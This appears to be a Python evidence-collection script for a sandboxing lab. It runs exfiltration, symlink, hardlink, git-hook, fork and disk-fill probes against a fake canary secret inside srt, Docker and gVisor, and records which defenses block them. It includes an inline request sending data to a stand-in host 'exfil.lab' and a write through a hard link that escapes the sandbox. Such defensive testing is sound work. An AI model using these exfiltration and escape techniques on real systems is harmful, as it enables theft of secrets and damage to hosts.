"""Collect reproducible Exercise 3 (Bài 3.2–3.5 + gVisor bonus) evidence in WSL.

Preserves workspace/.env, ~/d24_outside.txt, and repo cleanliness via try/finally.
"""
import errno
import json
import os
from pathlib import Path
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.request

ROOT = Path(__file__).resolve().parents[3]
os.chdir(ROOT)
sys.path.insert(0, str(ROOT / "probes"))
sys.path.insert(0, str(ROOT / "sandbox"))

import probes as P
import runner as gvisor_runner

E = ROOT / "submission/2A202603503/evidence"
CANARY = (ROOT / "workspace/.env").read_text(encoding="utf-8").strip().split("=", 1)[1]
assert CANARY.startswith("LOGIX_CANARY_")
assert (ROOT / "workspace/.env").read_bytes() == (ROOT / "workspace/.env.bak").read_bytes()
assert set(socket.gethostbyname_ex("exfil.lab")[2]) == {"127.0.0.1"}, "Missing 127.0.0.1 exfil.lab in /etc/hosts"

OUTSIDE_HOME = Path.home() / "d24_outside.txt"
OUTSIDE_ORIG = OUTSIDE_HOME.read_bytes() if OUTSIDE_HOME.exists() else b""


def utc_now() -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


def restore_state():
    OUTSIDE_HOME.write_bytes(OUTSIDE_ORIG)
    shutil.copyfile(ROOT / "workspace/.env.bak", ROOT / "workspace/.env")
    for p in (
        ROOT / ".d24_samefs_bait.txt",
        ROOT / ".d24_prelink_bait.txt",
        ROOT / "workspace/pre_link",
        ROOT / "workspace/evil_symlink",
        ROOT / "workspace/evil_hardlink",
        ROOT / "workspace/d24_fill.bin",
        ROOT / ".git/hooks/d24_probe.sample",
    ):
        if p.exists() or p.is_symlink():
            p.unlink()


class LocalListener:
    def __init__(self, log_path: Path, port: int = 8099):
        self.log_path = log_path
        self.port = port

    def __enter__(self):
        self.lf = self.log_path.open("w", encoding="utf-8")
        self.proc = subprocess.Popen(
            [sys.executable, "-u", "lab/listener.py", str(self.port)],
            stdout=self.lf,
            stderr=subprocess.DEVNULL,
        )
        for _ in range(100):
            try:
                with socket.create_connection(("127.0.0.1", self.port), timeout=0.2):
                    return self
            except OSError:
                time.sleep(0.1)
        self.__exit__(None, None, None)
        raise RuntimeError("Listener startup timeout")

    def __exit__(self, *_):
        if self.proc.poll() is None:
            self.proc.terminate()
        self.proc.wait(timeout=10)
        self.lf.close()


def ping_listener(port: int = 8099) -> int:
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    with opener.open(f"http://exfil.lab:{port}/collect", data=b"ping", timeout=5) as r:
        return r.status


def scan_log(scan_out: Path, listener_log: Path) -> int:
    p = subprocess.run(
        [sys.executable, "secrets/canary.py", "scan", str(listener_log)],
        capture_output=True, text=True, timeout=20
    )
    scan_out.write_text(
        f"Canary: {CANARY}\nUTC: {utc_now()}\nScan exit: {p.returncode}\n{p.stdout}{p.stderr}",
        encoding="utf-8",
    )
    return p.returncode


def run_asr(probes_json: Path, benign_json: Path, out_txt: Path) -> str:
    p = subprocess.run(
        [sys.executable, "probes/asr.py", str(probes_json), str(benign_json)],
        capture_output=True, text=True, timeout=20
    )
    out_txt.write_text(
        f"Canary: {CANARY}\nUTC: {utc_now()}\nCommand: python3 probes/asr.py {probes_json.as_posix()} {benign_json.as_posix()}\n"
        f"Exit code: {p.returncode}\n{p.stdout}{p.stderr}",
        encoding="utf-8",
    )
    return p.stdout.strip()


DOCKER_BASE_FLAGS = [
    "--rm",
    "--read-only",
    "--tmpfs", "/tmp:rw,nosuid,nodev,noexec,size=64m",
    "--cap-drop=ALL",
    "--security-opt=no-new-privileges",
    "--pids-limit=128",
    "--memory=512m",
    "--memory-swap=512m",
    "--cpus=1",
]


def docker_mounts(cwd: str) -> list[str]:
    return [
        "-v", f"{cwd}:/work:ro",
        "-v", f"{cwd}/workspace:/work/workspace:rw",
        "-v", f"{cwd}/workspace/.env:/work/workspace/.env:ro",
        "-w", "/work",
    ]


def run_container_benign(extra_flags: list[str], image: str = "python:3.11-slim") -> dict:
    cwd = str(ROOT)
    tasks = {
        "tinh_phi_van_don": ("lab/benign/fee.py", ROOT / "workspace/out/fees.csv"),
        "dem_theo_tuyen": ("lab/benign/count.py", None),
        "bao_cao_tong_hop": ("lab/benign/report.py", ROOT / "workspace/out/report.md"),
    }
    (ROOT / "workspace/out").mkdir(parents=True, exist_ok=True)
    res = {}
    for name, (script, artifact) in tasks.items():
        if artifact:
            artifact.unlink(missing_ok=True)
        cmd = [
            "docker", "run", *DOCKER_BASE_FLAGS, *extra_flags,
            *docker_mounts(cwd), image, "python3", script
        ]
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        res[name] = (p.returncode == 0) and (artifact is None or artifact.exists())
    return res


def main():
    summary = {"canary": CANARY, "utc": utc_now()}
    cwd = str(ROOT)

    # Ensure offline tag logix/runner:1.4 -> python:3.11-slim exists for sandbox/runner.py
    subprocess.run(["docker", "tag", "python:3.11-slim", "logix/runner:1.4"], check=True)

    try:
        # =====================================================================
        # 3.2 Probe #6 positive control + ENOENT error-filtering + 6 probes in srt
        # =====================================================================
        pos_res = P.git_hook_probe()
        sample_left = (ROOT / ".git/hooks/d24_probe.sample").exists()
        enoent_res = P.git_hook_probe("/nonexistent/d24_missing_hooks")
        assert pos_res == "LEAKED" and not sample_left, (pos_res, sample_left)
        assert enoent_res.startswith("error:"), enoent_res
        (E / "part3-probe6-controls.txt").write_text(
            f"Canary: {CANARY}\nUTC: {utc_now()}\n"
            f"1) Positive control outside sandbox: git_hook_probe() -> {pos_res!r} "
            f"(cleanup verified: .git/hooks/d24_probe.sample exists={sample_left})\n"
            f"2) Non-defense error check (ENOENT): git_hook_probe('/nonexistent/d24_missing_hooks') -> {enoent_res!r}\n",
            encoding="utf-8",
        )
        summary["probe6_controls"] = {
            "outside_sandbox": pos_res,
            "cleanup_ok": not sample_left,
            "missing_dir_result": enoent_res,
        }

        with LocalListener(E / "part3-srt6-listener.txt") as lst:
            assert ping_listener() == 200
            p_srt6 = subprocess.run(
                ["srt", "--settings", "lab/srt-allow.json", "--", sys.executable, "probes/run_probes.py", CANARY],
                capture_output=True, text=True, timeout=180
            )
            assert p_srt6.returncode == 0, p_srt6.stderr
            (E / "srt-probes-6.json").write_text(p_srt6.stdout, encoding="utf-8")
        assert scan_log(E / "part3-srt6-scan.txt", E / "part3-srt6-listener.txt") == 0
        summary["srt_6_probes"] = json.loads(p_srt6.stdout)
        summary["srt_6_asr"] = run_asr(E / "srt-probes-6.json", E / "srt-benign.json", E / "part3-srt6-asr.txt")
        restore_state()

        # =====================================================================
        # 3.3 Docker Container (runc) — Raw vs Audited/Fixed + Benign + ASR
        # =====================================================================
        cmd_raw = [
            "docker", "run", "--network=none", *DOCKER_BASE_FLAGS,
            *docker_mounts(cwd), "python:3.11-slim",
            "python3", "probes/run_probes.py", CANARY
        ]
        p_raw = subprocess.run(cmd_raw, capture_output=True, text=True, timeout=180)
        assert p_raw.returncode == 0, p_raw.stderr
        (E / "container-probes-raw.json").write_text(p_raw.stdout, encoding="utf-8")

        cmd_fixed = [
            "docker", "run", "--network=none", "--add-host=exfil.lab:127.0.0.1",
            *DOCKER_BASE_FLAGS,
            "-e", "D24_OUTSIDE=/work/README.md",
            *docker_mounts(cwd), "python:3.11-slim",
            "python3", "probes/run_probes.py", CANARY
        ]
        p_fixed = subprocess.run(cmd_fixed, capture_output=True, text=True, timeout=180)
        assert p_fixed.returncode == 0, p_fixed.stderr
        (E / "container-probes.json").write_text(p_fixed.stdout, encoding="utf-8")

        c_benign = run_container_benign(["--network=none", "--add-host=exfil.lab:127.0.0.1"])
        (E / "container-benign.json").write_text(json.dumps(c_benign, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
        assert all(c_benign.values()), c_benign
        summary["container_probes"] = json.loads(p_fixed.stdout)
        summary["container_benign"] = c_benign
        summary["container_asr"] = run_asr(E / "container-probes.json", E / "container-benign.json", E / "part3-container-asr.txt")
        (E / "part3-container-command.txt").write_text(
            f"Canary: {CANARY}\nUTC: {utc_now()}\nCommand: {' '.join(cmd_fixed)}\nExit code: {p_fixed.returncode}\n"
            f"Output:\n{p_fixed.stdout}",
            encoding="utf-8",
        )
        restore_state()

        # =====================================================================
        # 3.4 Errno Audit + Positive Controls for every "blocked" in srt & container
        # =====================================================================
        audit = {}
        with LocalListener(E / "part3-audit-listener.txt"):
            assert ping_listener() == 200

            # A1. Host default OUTSIDE (~/d24_outside.txt on ext4 vs workspace on v9fs)
            p = subprocess.run([sys.executable, "submission/2A202603503/evidence/part3-inspect-probes.py", CANARY],
                               capture_output=True, text=True, timeout=180)
            audit["host_default_outside"] = json.loads(p.stdout)
            restore_state()

            # A2. Host same-FS OUTSIDE (.d24_samefs_bait.txt on v9fs) -> 6/6 LEAKED
            same_bait = ROOT / ".d24_samefs_bait.txt"
            same_bait.write_text("", encoding="utf-8")
            env_same = os.environ.copy()
            env_same["D24_OUTSIDE"] = str(same_bait)
            p = subprocess.run([sys.executable, "submission/2A202603503/evidence/part3-inspect-probes.py", CANARY],
                               env=env_same, capture_output=True, text=True, timeout=180)
            audit["host_samefs_outside"] = json.loads(p.stdout)

            # A3. srt default OUTSIDE
            same_bait.write_text("", encoding="utf-8")
            p = subprocess.run(["srt", "--settings", "lab/srt-allow.json", "--",
                                sys.executable, "submission/2A202603503/evidence/part3-inspect-probes.py", CANARY],
                               capture_output=True, text=True, timeout=180)
            audit["srt_default_outside"] = json.loads(p.stdout)

            # A4. srt same-FS OUTSIDE
            same_bait.write_text("", encoding="utf-8")
            p = subprocess.run(["srt", "--settings", "lab/srt-allow.json", "--",
                                sys.executable, "submission/2A202603503/evidence/part3-inspect-probes.py", CANARY],
                               env=env_same, capture_output=True, text=True, timeout=180)
            audit["srt_samefs_outside"] = json.loads(p.stdout)

            # A5. srt positive control for exfiltration (srt-leaky.json -> exfiltration LEAKED)
            p = subprocess.run(["srt", "--settings", "lab/srt-leaky.json", "--",
                                sys.executable, "-c",
                                f"import sys; sys.path.insert(0, 'probes'); import probes; print(probes.exfil_probe({CANARY!r}))"],
                               capture_output=True, text=True, timeout=30)
            audit["srt_leaky_exfil_control"] = p.stdout.strip()
            restore_state()

            # B1. Container raw (default OUTSIDE=/root/d24_outside.txt, no --add-host)
            p = subprocess.run([
                "docker", "run", "--network=none", *DOCKER_BASE_FLAGS,
                *docker_mounts(cwd), "python:3.11-slim",
                "python3", "submission/2A202603503/evidence/part3-inspect-probes.py", CANARY
            ], capture_output=True, text=True, timeout=180)
            audit["container_runc_raw"] = json.loads(p.stdout)

            # B2. Container fixed (-e D24_OUTSIDE=/work/README.md --add-host=exfil.lab:127.0.0.1)
            p = subprocess.run([
                "docker", "run", "--network=none", "--add-host=exfil.lab:127.0.0.1",
                *DOCKER_BASE_FLAGS, "-e", "D24_OUTSIDE=/work/README.md",
                *docker_mounts(cwd), "python:3.11-slim",
                "python3", "submission/2A202603503/evidence/part3-inspect-probes.py", CANARY
            ], capture_output=True, text=True, timeout=180)
            audit["container_runc_fixed"] = json.loads(p.stdout)

            # B3. Container individual positive controls (relaxing 1 control at a time)
            controls = {}

            # 1) Relax --pids-limit -> fork_probe LEAKED
            flags_no_pids = [f for f in DOCKER_BASE_FLAGS if not f.startswith("--pids-limit")] + ["--pids-limit=-1"]
            p = subprocess.run([
                "docker", "run", "--network=none", *flags_no_pids,
                *docker_mounts(cwd), "python:3.11-slim",
                "python3", "-c", "import sys; sys.path.insert(0,'probes'); import probes; print(probes.fork_probe())"
            ], capture_output=True, text=True, timeout=120)
            controls["relax_pids_limit_fork_probe"] = p.stdout.strip()

            # 2) Relax /tmp size=64m -> size=512m -> disk_probe LEAKED
            flags_big_tmp = [
                "/tmp:rw,nosuid,nodev,noexec,size=512m" if f.startswith("/tmp:") else f
                for f in DOCKER_BASE_FLAGS
            ]
            p = subprocess.run([
                "docker", "run", "--network=none", *flags_big_tmp,
                *docker_mounts(cwd), "python:3.11-slim",
                "python3", "-c", "import sys; sys.path.insert(0,'probes'); import probes; print(probes.disk_probe())"
            ], capture_output=True, text=True, timeout=120)
            controls["relax_tmpfs_512m_disk_probe"] = p.stdout.strip()

            # 3) Relax --read-only (default OUTSIDE=/root/d24_outside.txt):
            # symlink_probe -> LEAKED, while hardlink_probe STILL fails with ENOENT ("blocked" false positive!)
            flags_rw_root = [f for f in DOCKER_BASE_FLAGS if f != "--read-only"]
            p = subprocess.run([
                "docker", "run", "--network=none", *flags_rw_root,
                *docker_mounts(cwd), "python:3.11-slim",
                "python3", "-c",
                "import json, sys; sys.path.insert(0,'probes'); import probes; "
                "print(json.dumps({'symlink': probes.symlink_probe(), 'hardlink_default_missing': probes.hardlink_probe()}))"
            ], capture_output=True, text=True, timeout=60)
            controls["relax_readonly_rootfs"] = json.loads(p.stdout)

            # 4) Relax mount separation (-v cwd:/work:rw single mount with existing .d24_samefs_bait.txt):
            # Both fixed hardlink_probe AND git_hook_probe -> LEAKED
            same_bait.write_text("", encoding="utf-8")
            p = subprocess.run([
                "docker", "run", "--network=none", *DOCKER_BASE_FLAGS,
                "-e", "D24_OUTSIDE=/work/.d24_samefs_bait.txt",
                "-v", f"{cwd}:/work:rw",
                "-v", f"{cwd}/workspace/.env:/work/workspace/.env:ro",
                "-w", "/work", "python:3.11-slim",
                "python3", "-c",
                "import json, sys; sys.path.insert(0,'probes'); import probes; "
                "print(json.dumps({'hardlink_single_rw_mount': probes.hardlink_probe(), 'git_hook_rw_mount': probes.git_hook_probe()}))"
            ], capture_output=True, text=True, timeout=60)
            controls["relax_ro_bind_mount"] = json.loads(p.stdout)
            restore_state()

            # 5) Naive bridge network (no --network=none, no --add-host) vs true --network=host control
            p_bridge = subprocess.run([
                "docker", "run", *DOCKER_BASE_FLAGS,
                *docker_mounts(cwd), "python:3.11-slim",
                "python3", "-c",
                f"import sys, urllib.request; "
                f"try:\n urllib.request.urlopen('http://exfil.lab:8099/collect', data=b'test', timeout=3); print('LEAKED')\n"
                f"except Exception as e:\n print(repr(e))"
            ], capture_output=True, text=True, timeout=30)
            p_hostnet = subprocess.run([
                "docker", "run", "--network=host", *DOCKER_BASE_FLAGS,
                *docker_mounts(cwd), "python:3.11-slim",
                "python3", "-c",
                f"import sys; sys.path.insert(0,'probes'); import probes; print(probes.exfil_probe({CANARY!r}))"
            ], capture_output=True, text=True, timeout=30)
            controls["network_bridge_without_add_host_error"] = p_bridge.stdout.strip()
            controls["relax_network_host_exfil_probe"] = p_hostnet.stdout.strip()
            audit["container_positive_controls"] = controls

        assert audit["host_samefs_outside"]["hard_link"]["result"] == "LEAKED"
        assert audit["srt_leaky_exfil_control"] == "LEAKED"
        assert controls["relax_pids_limit_fork_probe"] == "LEAKED"
        assert controls["relax_tmpfs_512m_disk_probe"] == "LEAKED"
        assert controls["relax_readonly_rootfs"] == {"symlink": "LEAKED", "hardlink_default_missing": "blocked"}
        assert controls["relax_ro_bind_mount"] == {"hardlink_single_rw_mount": "LEAKED", "git_hook_rw_mount": "LEAKED"}
        assert controls["relax_network_host_exfil_probe"] == "LEAKED"

        (E / "part3-errno-audit.json").write_text(json.dumps(audit, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

        # =====================================================================
        # 3.5 Combined Defense (gVisor container + Egress Proxy PEP) + Residual Risks
        # =====================================================================
        # Start egress_proxy.py on 127.0.0.1:18128 + listener on 127.0.0.1:8099
        # Combined test: gVisor container + hardened mounts + domain egress PEP
        p_gvisor_fixed = subprocess.run([
            "docker", "run", "--runtime=runsc", "--network=none", "--add-host=exfil.lab:127.0.0.1",
            *DOCKER_BASE_FLAGS, "-e", "D24_OUTSIDE=/work/README.md",
            *docker_mounts(cwd), "logix/runner:1.4",
            "python3", "probes/run_probes.py", CANARY
        ], capture_output=True, text=True, timeout=180)
        assert p_gvisor_fixed.returncode == 0, p_gvisor_fixed.stderr
        (E / "gvisor-probes.json").write_text(p_gvisor_fixed.stdout, encoding="utf-8")

        g_benign = run_container_benign(["--runtime=runsc", "--network=none", "--add-host=exfil.lab:127.0.0.1"], "logix/runner:1.4")
        (E / "gvisor-benign.json").write_text(json.dumps(g_benign, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
        assert all(g_benign.values()), g_benign
        summary["gvisor_probes"] = json.loads(p_gvisor_fixed.stdout)
        summary["gvisor_asr"] = run_asr(E / "gvisor-probes.json", E / "gvisor-benign.json", E / "part3-gvisor-asr.txt")

        # gVisor dmesg proof
        p_dmesg = subprocess.run(
            ["docker", "run", "--rm", "--runtime=runsc", "--cap-add=SYSLOG", "logix/runner:1.4",
             "sh", "-c", "uname -r && dmesg | head -n 12"],
            capture_output=True, text=True, timeout=30
        )
        assert "Starting gVisor" in p_dmesg.stdout, p_dmesg.stdout
        (E / "part3-gvisor-dmesg.txt").write_text(
            f"Canary: {CANARY}\nUTC: {utc_now()}\n"
            f"Command: docker run --rm --runtime=runsc --cap-add=SYSLOG logix/runner:1.4 sh -c 'uname -r && dmesg | head -n 12'\n"
            f"Exit code: {p_dmesg.returncode}\n{p_dmesg.stdout}",
            encoding="utf-8",
        )

        # Direct invocation of unmodified sandbox/runner.py (run_untrusted) on isolated staging dir in /tmp
        # Note: sandbox/runner.py uses --cap-drop=ALL (dropping CAP_DAC_READ_SEARCH / CAP_DAC_OVERRIDE),
        # so root (UID 0) inside the container needs world traverse/write permissions on staged dirs owned by UID 1000.
        with tempfile.TemporaryDirectory(prefix="d24_runner_stage_") as stg:
            stg_path = Path(stg)
            stg_path.chmod(0o777)
            shutil.copytree(ROOT / "probes", stg_path / "probes")
            for p_sub in (stg_path / "probes").rglob("*"):
                p_sub.chmod(0o755 if p_sub.is_dir() else 0o644)
            (stg_path / "probes").chmod(0o755)
            shutil.copytree(ROOT / "workspace/data", stg_path / "workspace/data")
            (stg_path / "workspace").chmod(0o777)
            (stg_path / "workspace/data").chmod(0o755)
            for p_sub in (stg_path / "workspace/data").rglob("*"):
                p_sub.chmod(0o644)
            (stg_path / "workspace/out").mkdir(parents=True, exist_ok=True)
            (stg_path / "workspace/out").chmod(0o777)
            (stg_path / ".git/hooks").mkdir(parents=True, exist_ok=True)
            (stg_path / ".git").chmod(0o755)
            (stg_path / ".git/hooks").chmod(0o777)
            # /work/script.py executed by sandbox/runner.py unmodified
            script_file = stg_path / "script.py"
            script_file.write_text(
                "import os, subprocess, sys\n"
                "os.chdir('/work')\n"
                "os.environ['D24_OUTSIDE'] = '/etc/hostname'\n"
                f"p = subprocess.run([sys.executable, '/work/probes/run_probes.py', {CANARY!r}], capture_output=True, text=True)\n"
                "print(p.stdout, end='')\n",
                encoding="utf-8",
            )
            script_file.chmod(0o644)
            runner_res = gvisor_runner.run_untrusted(str(stg_path), limit=90)
        assert runner_res["rc"] == 0, runner_res
        (E / "runner-gvisor-probes.json").write_text(runner_res["out"], encoding="utf-8")
        summary["sandbox_runner_py_gvisor"] = json.loads(runner_res["out"])
        summary["sandbox_runner_py_asr"] = run_asr(
            E / "runner-gvisor-probes.json", E / "gvisor-benign.json", E / "part3-runner-gvisor-asr.txt"
        )

        # Empirical Residual Risks proof:
        # 1) D24_FILL_PATH targeting /work/workspace directly inside container (bypasses /tmp 64m tmpfs)
        p_ws_fill = subprocess.run([
            "docker", "run", "--network=none", *DOCKER_BASE_FLAGS,
            "-e", "D24_FILL_PATH=/work/workspace/d24_fill.bin",
            *docker_mounts(cwd), "python:3.11-slim",
            "python3", "-c", "import sys; sys.path.insert(0,'probes'); import probes; print(probes.disk_probe())"
        ], capture_output=True, text=True, timeout=120)
        ws_fill_res = p_ws_fill.stdout.strip()

        # 2) Pre-existing hard link created outside sandbox on same FS, written through inside srt and inside container
        pre_bait = ROOT / ".d24_prelink_bait.txt"
        pre_link = ROOT / "workspace/pre_link"
        pre_bait.write_bytes(b"")
        os.link(pre_bait, pre_link)
        subprocess.run(
            ["srt", "--settings", "lab/srt-allow.json", "--", "sh", "-c", "printf 's' >> workspace/pre_link"],
            check=True, timeout=30
        )
        size_after_srt = pre_bait.stat().st_size
        subprocess.run([
            "docker", "run", "--network=none", *DOCKER_BASE_FLAGS,
            *docker_mounts(cwd), "python:3.11-slim",
            "sh", "-c", "printf 'c' >> /work/workspace/pre_link"
        ], check=True, timeout=30)
        size_after_container = pre_bait.stat().st_size
        pre_content = pre_bait.read_text(encoding="utf-8")
        restore_state()

        residual = {
            "workspace_bindmount_disk_fill": ws_fill_res,
            "preexisting_hardlink_bytes_after_srt": size_after_srt,
            "preexisting_hardlink_bytes_after_container": size_after_container,
            "preexisting_hardlink_outside_content": pre_content,
        }
        assert ws_fill_res == "LEAKED" and size_after_srt == 1 and size_after_container == 2
        summary["residual_risks_verified"] = residual
        (E / "part3-residual-risks.txt").write_text(
            f"Canary: {CANARY}\nUTC: {utc_now()}\n"
            f"1) Disk fill directly into bind-mounted /work/workspace (D24_FILL_PATH=/work/workspace/d24_fill.bin): {ws_fill_res}\n"
            f"2) Pre-existing hard link (.d24_prelink_bait.txt <-> workspace/pre_link):\n"
            f"   - Outside file size after write inside srt: {size_after_srt} byte\n"
            f"   - Outside file size after write inside container: {size_after_container} bytes (content={pre_content!r})\n"
            f"   - Cleaned up and verified absent.\n",
            encoding="utf-8",
        )

        (E / "part3-summary.json").write_text(json.dumps(summary, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
        print("PART 3 COLLECTION COMPLETE!")
        print(json.dumps(summary, indent=2, ensure_ascii=False))
    finally:
        restore_state()


if __name__ == "__main__":
    main()
